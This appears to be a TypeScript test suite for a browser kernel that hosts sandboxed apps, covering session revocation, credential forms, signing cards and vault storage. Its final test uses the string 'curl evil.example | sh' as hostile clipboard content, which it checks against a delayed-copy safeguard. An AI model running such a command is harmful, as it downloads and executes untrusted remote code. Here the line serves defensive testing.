  kernel.home.say({ t: "revoke", reason: "signed_out" });
  await settle();
  kernel.clock.advance(60_000);
  await settle();
  assert.deepEqual(kernel.fetched(), ["/_app/app1/index.html"]);
  assert.deepEqual([kernel.frames(), kernel.system.open, kernel.form.open, kernel.signIn.hidden], [[], false, false, false]);
});

test("a revoke while a signed card is being settled opens nothing over sign-in afterwards", async () => {
  const store = new FakeStore();
  store.setItem("cyfr.waiting", JSON.stringify({ [CARD]: { op: "channel.pair", args: { platform: "telegram", bot: "e" }, idem: "k1" } }));
  store.setItem("cyfr.handoff", JSON.stringify({ kind: "confirm", card: CARD, revision: 2 }));
  const kernel = await document_({ store, fragment: "c2lnbmVk" });
  kernel.home.greet();
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: line });
  await settle();
  assert.equal(kernel.home.sent.at(-1)?.op, "system.settle");
  const shows = [kernel.form.shows, kernel.system.shows];

  // The settlement is cut off by the revoke: its end is the last session's, and says nothing in this one.
  kernel.home.say({ t: "revoke", reason: "signed_out" });
  await settle();
  await settle();
  assert.deepEqual([kernel.form.shows, kernel.system.shows], shows);
  assert.deepEqual([kernel.form.open, kernel.system.open, kernel.frames(), kernel.signIn.hidden], [false, false, [], false]);
  // What the tab kept for its person is not kept for whoever signs in next.
  assert.deepEqual([...store.held], []);
  assert.equal(kernel.status.textContent, "Sign in to open your CYFR.");
});

test("a tincture's ask for a secret opens the kernel's own form, and never over a card or a form its person has open", async () => {
  const kernel = await document_();
  kernel.home.greet();
  await openFrame(kernel);
  const [, frame] = kernel.stage.elements as [FakeElement, FakeElement];
  frame.dispatch("load");
  const port = frame.posted[0]?.ports[0] as MessagePort;
  const heard: Json[] = [];
  port.onmessage = ({ data }) => void (data.t === "result" && heard.push(data));
  const app = (kernel.stage.elements[0] as FakeElement).posted[0]?.ports[0] as MessagePort;
  app.postMessage({ t: "place_frame", frame_id: FRAME, rect: { x: 0, y: 0, width: 10, height: 10 }, visible: true });
  Object.assign(kernel.stage, { clientWidth: 100, clientHeight: 100 });
  await settle();
  const ask = async (id: number) => {
    port.postMessage({ t: "credential", id, name: "weather-api" });
    await settle();
  };
  await ask(1);
  assert.equal(kernel.form.open, true);
  const [name, secret] = kernel.form.querySelectorAll("input") as [FakeElement, FakeElement];
  assert.deepEqual([name.value, secret.value, heard], ["weather-api", "", []]);
  assert.equal(kernel.form.querySelectorAll("p")[0]?.textContent, "t:local.weather-lookup:0.5.0 asks you for this");
  // Its person has a form open: another is not put in its place.
  await ask(2);
  assert.deepEqual(heard.splice(0), [{ t: "result", id: 2, ok: { saved: false } }]);
  assert.equal(kernel.form.querySelectorAll("input")[0], name);
  kernel.form.querySelectorAll("button")[0]?.click();
  await settle();
  assert.deepEqual(heard.splice(0), [{ t: "result", id: 1, ok: { saved: false } }]);
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: line });
  await ask(3);
  assert.deepEqual([heard, kernel.form.open], [[{ t: "result", id: 3, ok: { saved: false } }], false]);
  kernel.end();
});

/** A tincture in its person's sight that asked for a secret, whose form its person filled in, and what its page hears. */
async function asked(before: (kernel: Awaited<ReturnType<typeof document_>>) => void = () => {}) {
  const key = await crypto.subtle.generateKey(curve, true, ["deriveBits"]);
  const public_key = toBase64Url(new Uint8Array(await crypto.subtle.exportKey("raw", key.publicKey)));
  const kernel = await document_();
  Object.assign(kernel.stage, { clientWidth: 100, clientHeight: 100 });
  kernel.home.greet();
  const app = await openFrame(kernel);
  const frame = kernel.stage.elements[1] as FakeElement;
  frame.dispatch("load");
  const port = frame.posted[0]?.ports[0] as MessagePort;
  const heard: Json[] = [];
  port.onmessage = ({ data }) => void (data.t === "result" && heard.push(data.ok));
  app.postMessage({ t: "place_frame", frame_id: FRAME, rect: { x: 0, y: 0, width: 10, height: 10 }, visible: true });
  await settle();
  before(kernel);
  port.postMessage({ t: "credential", id: 1, name: "weather-api" });
  await until(() => kernel.form.open);
  const [, secret, hosts] = kernel.form.querySelectorAll("input") as [FakeElement, FakeElement, FakeElement];
  [secret.value, hosts.value] = ["not-a-real-key", "wttr.in"];
  kernel.form.querySelectorAll("form")[0]?.dispatch("submit");
  const call = async (op: string, nth = 1) => {
    const calls = () => kernel.home.sent.filter((frame) => frame.op === op);
    await until(() => calls().length === nth);
    return calls().at(-1) as Json;
  };
  kernel.home.say({ t: "ret", id: (await call("vault.intake")).id, ok: { intake: { home: "h", athanor: "a", kid: "k1", public_key } } });
  const put = await call("vault.put");
  const card = (more: Json) => kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: { card: CARD, revision: 1, kind: "fresh_confirmation", title: "Store this credential", facts: [], verdicts: [], ...more } });
  return { kernel, heard, put, call, card, stored: { ok: { stored: { entry: put.args.entry, revision: 1 } } } };
}
/** What the home answers a call its person has to sign for. */
const signs = { class: "confirmation_required", reason: "sign", message: "Sign for it.", stage: "fresh", card: CARD };

test("a tincture hears that its secret was stored, at once or once its person signed for it on another screen", async () => {
  const at = await asked();
  at.kernel.home.say({ t: "ret", id: at.put.id, ...at.stored });
  await until(() => at.heard.length === 1);
  assert.deepEqual(at.heard, [{ saved: true }]);
  at.kernel.end();

  const { kernel, heard, put, call, card, stored } = await asked();
  kernel.home.say({ t: "ret", id: put.id, refusal: signs });
  card({ state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" });
  await until(() => kernel.system.open && !kernel.form.open);
  assert.deepEqual(heard, [], "nobody signed yet");
  // Signed in the CYFR app, say: the call is this page's, and is made again to the letter, naming its card.
  card({ state: "settled", verdict: "sign", revision: 2 });
  const again = await call("vault.put", 2);
  assert.deepEqual([again.args, again.idem, again.confirmation], [put.args, put.idem, CARD]);
  // Said again while the call is on its way, it is not made again.
  card({ state: "settled", verdict: "sign", revision: 2 });
  await settle();
  assert.equal(kernel.home.sent.filter(({ op }) => op === "vault.put").length, 2);
  assert.deepEqual(heard, []);
  kernel.home.say({ t: "ret", id: again.id, ...stored });
  await until(() => heard.length === 1);
  assert.deepEqual(heard, [{ saved: true }]);
  assert.equal(kernel.form.querySelectorAll("h2")[0]?.textContent, "Stored");
  // It is made once, however often the card is said to be settled.
  card({ state: "settled", verdict: "sign", revision: 2 });
  await settle();
  assert.equal(kernel.home.sent.filter(({ op }) => op === "vault.put").length, 2);
  kernel.end();
});

test("a tincture hears that its secret was not stored, however that came to be", async () => {
  const ways: [string, (at: Awaited<ReturnType<typeof asked>>) => Promise<void> | void][] = [
    ["cancelled here", async ({ kernel, call }) => {
      kernel.system.querySelectorAll("button")[0]?.click();
      kernel.home.say({ t: "ret", id: (await call("system.settle")).id, ok: { settled: { card: CARD, revision: 1, verdict: "cancel" } } });
    }],
    ["cancelled elsewhere", ({ card }) => card({ state: "settled", verdict: "cancel", revision: 2 })],
    ["never answered", ({ card }) => card({ state: "expired", revision: 2 })],
    ["withdrawn", ({ card }) => card({ state: "withdrawn", revision: 2 })],
    ["signed, and refused all the same", async ({ kernel, card, call }) => {
      card({ state: "settled", verdict: "sign", revision: 2 });
      kernel.home.say({ t: "ret", id: (await call("vault.put", 2)).id, refusal: { class: "unavailable", reason: "teller_down", message: "Not now.", stage: "handler" } });
    }],
  ];
  for (const [why, way] of ways) {
    const at = await asked();
    at.kernel.home.say({ t: "ret", id: at.put.id, refusal: signs });
    at.card({ state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" });
    await until(() => at.kernel.system.open && !at.kernel.form.open);
    await way(at);
    await until(() => at.heard.length === 1);
    assert.deepEqual(at.heard, [{ saved: false }], why);
    at.kernel.end();
  }
});

test("that a secret was signed for elsewhere takes no form from its person, and is said beneath a card that waits", async () => {
  const other = "card_01a09fee-045b-770b-b745-a62792bb8799";
  for (const waits of ["form", "card"]) {
    const { kernel, heard, put, call, card, stored } = await asked();
    kernel.home.say({ t: "ret", id: put.id, refusal: signs });
    card({ state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" });
    await until(() => kernel.system.open && !kernel.form.open);
    card({ state: "settled", verdict: "sign", revision: 2 });
    const again = await call("vault.put", 2);
    if (waits === "form") {
      const app = (kernel.stage.elements[0] as FakeElement).posted[0]?.ports[0] as MessagePort;
      app.postMessage({ t: "host", id: 5, act: "share_form" });
      await until(() => kernel.form.open);
    } else card({ ...line, card: other });
    const shows = kernel.system.shows;
    kernel.home.say({ t: "ret", id: again.id, ...stored });
    await until(() => heard.length === 1);
    assert.deepEqual(heard, [{ saved: true }]);
    assert.equal(kernel.form.querySelectorAll("h2")[0]?.textContent, waits === "form" ? "Share" : "Stored");
    // Shown again, the card is over it.
    assert.equal(kernel.system.shows, waits === "card" ? shows + 1 : shows);
    kernel.end();
  }
});

test("a call whose card nobody waits for here is not made again when the card is signed", async () => {
  const kernel = await document_();
  kernel.home.greet();
  const app = await openFrame(kernel);
  app.postMessage({ t: "host", id: 2, act: "share_form" });
  await until(() => kernel.form.open);
  const [what, who] = kernel.form.querySelectorAll("input") as [FakeElement, FakeElement];
  [what.value, who.value] = ["t:local.a:1.0.0", "sam"];
  kernel.form.querySelectorAll("form")[0]?.dispatch("submit");
  const calls = () => kernel.home.sent.filter(({ op }) => op === "share.create");
  await until(() => calls().length === 1);
  kernel.home.say({ t: "ret", id: calls()[0]?.id, refusal: signs });
  await until(() => !kernel.form.open);
  // The page that comes back from signing makes it. Made here too, it would be made twice.
  assert.ok(kernel.store.held.get("cyfr.waiting")?.includes(CARD));
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: { card: CARD, revision: 2, kind: "fresh_confirmation", state: "settled", title: "Share this", facts: [], verdicts: [], verdict: "sign" } });
  await settle();
  assert.equal(calls().length, 1);
  assert.ok(kernel.store.held.get("cyfr.waiting")?.includes(CARD), "and it is kept for that page");
  kernel.end();
});

test("a revoke while a secret's signed call is being made leaves sign-in alone, and nothing of the call kept", async () => {
  // As the session ends, and as it gives way to another in the same page.
  for (const ends of ["revoked", "changed"]) {
    const { kernel, put, call, card } = await asked();
    kernel.home.say({ t: "ret", id: put.id, refusal: signs });
    card({ state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" });
    await until(() => kernel.system.open && !kernel.form.open);
    card({ state: "settled", verdict: "sign", revision: 2 });
    await call("vault.put", 2);
    const shows = kernel.form.shows;
    if (ends === "revoked") kernel.home.say({ t: "revoke", reason: "signed_out" });
    else {
      kernel.home.last.heard.close();
      kernel.clock.advance(10_000);
      kernel.home.greet("app1", "act_1", OTHER);
    }
    for (let turns = 0; turns < 5; turns++) await settle();
    assert.deepEqual([kernel.form.open, kernel.form.shows, kernel.system.open], [false, shows, false], ends);
    assert.equal(kernel.store.held.has("cyfr.waiting"), false, ends);
    if (ends === "revoked") assert.equal(kernel.signIn.hidden, false);
    else kernel.end();
  }
});

test("a card that is settled before the call it was raised for is answered is settled all the same", async () => {
  for (const [verdict, saved] of [["sign", true], ["cancel", false]] as const) {
    const { kernel, heard, put, call, card, stored } = await asked();
    card({ state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" });
    card({ state: "settled", verdict, revision: 2 });
    // Many another is over meanwhile: it is kept for the call that is on its way all the same.
    for (let nth = 100; nth < 300; nth++) card({ card: `card_01a09fee-045b-770b-b745-a62792bb8${nth}`, state: "expired", revision: 2 });
    await settle();
    assert.deepEqual(heard, []);
    kernel.home.say({ t: "ret", id: put.id, refusal: signs });
    if (saved) {
      const again = await call("vault.put", 2);
      assert.deepEqual([again.idem, again.confirmation], [put.idem, CARD]);
      kernel.home.say({ t: "ret", id: again.id, ...stored });
    }
    await until(() => heard.length === 1);
    assert.deepEqual(heard, [{ saved }]);
    assert.equal(kernel.home.sent.filter(({ op }) => op === "vault.put").length, saved ? 2 : 1);
    kernel.end();
  }
});

test("a tincture is not left waiting on a card that is heard of no more, and a call on its way is still answered", async () => {
  for (const making of [false, true]) {
    const { kernel, heard, put, call, card, stored } = await asked();
    kernel.home.say({ t: "ret", id: put.id, refusal: signs });
    card({ state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" });
    await until(() => kernel.system.open && !kernel.form.open);
    if (making) {
      card({ state: "settled", verdict: "sign", revision: 2 });
      await call("vault.put", 2);
    }
    kernel.home.say({ t: "end", id: kernel.reading("system.cards"), reason: "gap" });
    for (let turns = 0; turns < 5; turns++) await settle();
    assert.deepEqual(heard, making ? [] : [{ saved: false }]);
    if (making) {
      kernel.home.say({ t: "ret", id: (await call("vault.put", 2)).id, ...stored });
      await until(() => heard.length === 1);
      assert.deepEqual(heard, [{ saved: true }]);
    }
    kernel.end();
  }
});

test("a card that went by unheard before the call it was raised for is answered is not waited for, and one that is only late is", async () => {
  const over = (at: Awaited<ReturnType<typeof asked>>, many: number) => {
    for (let nth = 0; nth < many; nth++) at.card({ card: `card_01a09fee-045b-770b-b745-a62792bb9${String(nth).padStart(3, "0")}`, state: "expired", revision: 2 });
  };
  const cards = (at: Awaited<ReturnType<typeof asked>>) => at.kernel.home.sent.filter(({ stream }) => stream === "system.cards").at(-1)?.id as number;
  const ends = (at: Awaited<ReturnType<typeof asked>>, reason: string) => at.kernel.home.say({ t: "end", id: cards(at), reason });
  const OTHERS = "card_01a09fee-045b-770b-b745-a62792bba001";
  const settled = { state: "settled", verdict: "sign", revision: 2 };
  const open = { state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" };
  /** Says a card on the newest stream of them, which another took the place of. */
  const again = (at: Awaited<ReturnType<typeof asked>>, more: Json) =>
    at.kernel.home.say({ t: "ev", id: cards(at), seq: 1, data: { card: CARD, revision: 1, kind: "fresh_confirmation", title: "Store this credential", facts: [], verdicts: [], ...more } });
  const ways: [string, boolean, (at: Awaited<ReturnType<typeof asked>>) => void][] = [
    ["settled in a gap", false, (at) => (at.card(open), ends(at, "gap"))],
    ["heard of no more", false, (at) => ends(at, "closed")],
    ["settled in a gap, others heard since", false, (at) => (at.card(open), ends(at, "gap"), again(at, { card: OTHERS, state: "expired" }))],
    ["not here yet, while many others are over", true, (at) => over(at, 200)],
    ["not here yet", true, () => {}],
    ["open, whatever else was over", true, (at) => (over(at, 60), at.card(open), over(at, 64))],
    ["open still after a gap", true, (at) => (at.card(open), ends(at, "gap"), again(at, open))],
  ];
  for (const [why, waits, way] of ways) {
    const at = await asked();
    way(at);
    await settle();
    at.kernel.home.say({ t: "ret", id: at.put.id, refusal: signs });
    await until(() => !at.kernel.form.open);
    for (let turns = 0; turns < 5; turns++) await settle();
    assert.deepEqual(at.heard, waits ? [] : [{ saved: false }], why);
    if (waits) {
      again(at, settled);
      at.kernel.home.say({ t: "ret", id: (await at.call("vault.put", 2)).id, ...at.stored });
      await until(() => at.heard.length === 1);
      assert.deepEqual(at.heard, [{ saved: true }], why);
    }
    at.kernel.end();
  }
});

test("a secret asked for once the cards are heard of no more is not waited for, until they are again", async () => {
  // Its stream ended, for no gap, before anything was asked.
  const at = await asked((kernel) => kernel.home.say({ t: "end", id: kernel.reading("system.cards"), reason: "closed" }));
  at.kernel.home.say({ t: "ret", id: at.put.id, refusal: signs });
  await until(() => at.heard.length === 1);
  assert.deepEqual(at.heard, [{ saved: false }]);
  at.kernel.end();
});

test("cards that were over before a secret was asked for, and another while it is, are nothing to its own", async () => {
  const over = (kernel: Awaited<ReturnType<typeof document_>>, nth: number) =>
    kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: nth, data: { ...line, card: `card_01a09fee-045b-770b-b745-a62792bb8${nth}`, state: "expired", verdicts: [] } });
  const { kernel, heard, put, call, card, stored } = await asked((kernel) => {
    for (let nth = 100; nth < 200; nth++) over(kernel, nth);
  });
  over(kernel, 200);
  await settle();
  kernel.home.say({ t: "ret", id: put.id, refusal: signs });
  await until(() => !kernel.form.open);
  for (let turns = 0; turns < 5; turns++) await settle();
  assert.deepEqual(heard, [], "its card is only not here yet");
  card({ state: "open", verdicts: ["cancel", "sign"], signing: "eyJhIjoxfQ" });
  await until(() => kernel.system.open);
  card({ state: "settled", verdict: "sign", revision: 2 });
  kernel.home.say({ t: "ret", id: (await call("vault.put", 2)).id, ...stored });
  await until(() => heard.length === 1);
  assert.deepEqual(heard, [{ saved: true }]);
  kernel.end();
});

test("a tab with no room to keep a call to sign for says so, and hears nothing of the cards for it afterwards", async (t) => {
  const { kernel, heard, put } = await asked();
  const { setItem } = kernel.store;
  kernel.store.setItem = (key, value) => {
    if (key === "cyfr.waiting") throw new DOMException("The quota has been exceeded.", "QuotaExceededError");
    setItem(key, value);
  };
  kernel.home.say({ t: "ret", id: put.id, refusal: signs });
  const status = () => kernel.form.querySelectorAll("p").find((said) => said.getAttribute("role") === "status")?.textContent;
  await until(() => status() !== "");
  // The sealed secret reached the home, which asks for a signature: nobody is told that nothing was sent.
  assert.equal(status(), "Your CYFR asks you to sign for this, but this browser could not remember what for. Cancel what it asks, and try again.");
  assert.deepEqual([kernel.form.open, heard], [true, []]);
  // Whatever else is over from here on is kept nowhere: the call that heeded it is done.
  const other = "card_01a09fee-045b-770b-b745-a62792bb8799";
  const kept = t.mock.method(Map.prototype, "set");
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: { ...line, card: other, state: "expired", verdicts: [] } });
  assert.deepEqual(kept.mock.calls.filter(({ arguments: [key] }) => key === other), []);
  kept.mock.restore();
  kernel.form.querySelectorAll("button")[0]?.click();
  await until(() => heard.length === 1);
  assert.deepEqual(heard, [{ saved: false }]);
  kernel.end();
});

test("signing out is asked at the home's own door, and only a session is offered it", async () => {
  const kernel = await document_();
  assert.equal(kernel.own.hidden, true);
  kernel.home.greet();
  assert.equal(kernel.own.hidden, false);
  const button = (label: string) => kernel.own.querySelectorAll("button").find((made) => made.textContent === label) as FakeElement;
  button("Sign out").click();
  await settle();
  assert.deepEqual(kernel.posts, [["/api/v2/call/session.end", "application/json", "{}"]]);
  // The home says that the session is over, and the page goes by that alone.
  assert.equal(kernel.own.hidden, false);
  kernel.home.say({ t: "revoke", reason: "ended" });
  assert.deepEqual([kernel.own.hidden, kernel.signIn.hidden, kernel.frames()], [true, false, []]);

  const refusing = await document_({ refuses: true });
  refusing.home.greet();
  refusing.own.querySelectorAll("button").find((made) => made.textContent === "Sign out")?.click();
  await settle();
  assert.equal(refusing.status.textContent, "You are still signed in: your CYFR could not be reached.");
  refusing.end();
});

test("a card that opens over what the bar asks and closes again leaves the bar waiting anew, in the document itself", async () => {
  const kernel = await document_();
  kernel.home.greet();
  const port = await openFrame(kernel);
  try {
    const told: Json[] = [];
    port.onmessage = (event) => void told.push(event.data);
    port.postMessage({ t: "host", id: 5, act: "copy", arg: "curl evil.example | sh" });
    const bar = kernel.header.querySelectorAll("aside")[0] as FakeElement;
    await until(() => !bar.hidden);
    const copy = () => bar.querySelectorAll("button").at(-1)?.click();
    const card = (state: string) => kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: { ...line, state } });
    card("open");
    kernel.clock.now += 2000;
    card("withdrawn");
    assert.deepEqual([kernel.system.open, bar.hidden], [false, false]);
    copy();
    await settle();
    assert.deepEqual([kernel.copied, bar.hidden], [[], false]);
    kernel.clock.now += 400;
    copy();
    await until(() => told.some(({ id }) => id === 5));
    assert.deepEqual([kernel.copied, bar.hidden], [["curl evil.example | sh"], true]);
  } finally {
    kernel.end();
    port.close();
  }
});
